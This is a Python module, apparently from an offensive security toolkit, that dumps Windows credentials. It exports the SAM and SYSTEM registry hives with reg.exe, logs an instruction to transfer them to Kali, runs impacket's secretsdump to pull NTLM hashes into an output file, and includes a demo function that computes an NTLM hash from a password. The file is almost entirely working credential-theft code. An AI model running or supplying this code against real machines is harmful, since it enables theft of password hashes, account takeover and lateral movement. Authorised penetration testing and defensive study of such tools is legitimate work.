import subprocess
import os
from utils.helpers import log, save_to_file

def export_sam_hive(output_dir="output/hashes"):
    log("Exporting SAM and SYSTEM hives...", "INFO")
    try:
        subprocess.run(
            ["reg", "export", "HKLM\\SAM",
             os.path.join(output_dir, "sam.hiv"), "/y"],
            check=True, capture_output=True
        )
        subprocess.run(
            ["reg", "export", "HKLM\\SYSTEM",
             os.path.join(output_dir, "system.hiv"), "/y"],
            check=True, capture_output=True
        )
        log("Hives exported successfully!", "SUCCESS")
        log("Transfer sam.hiv + system.hiv to Kali.", "INFO")

    except FileNotFoundError:
        log("reg.exe not found. Run this module on Windows only.", "ERROR")
    except subprocess.CalledProcessError as e:
        log(f"Export failed: {e}", "ERROR")

def parse_with_secretsdump(sam_path, system_path):
    try:
        log("Running secretsdump...", "INFO")
        result = subprocess.run(
            ["python3", "-m", "impacket.examples.secretsdump",
             "-sam", sam_path, "-system", system_path, "LOCAL"],
            capture_output=True, text=True
        )
        lines = result.stdout.strip().split("\n")
        hashes = [l for l in lines if ":::" in l]

        if hashes:
            save_to_file("output/hashes/windows_ntlm.txt", hashes)
            log(f"Extracted {len(hashes)} NTLM hashes", "SUCCESS")
        else:
            log("No hashes found. Check your hive files.", "WARN")

        return hashes

    except Exception as e:
        log(f"secretsdump error: {e}", "ERROR")
        return []

def simulate_ntlm_hash(password):
    import hashlib
    hash_obj = hashlib.new("md4")
    hash_obj.update(password.encode("utf-16-le"))
    ntlm = hash_obj.hexdigest()
    log(f"NTLM hash generated for demo purposes", "INFO")
    return ntlm
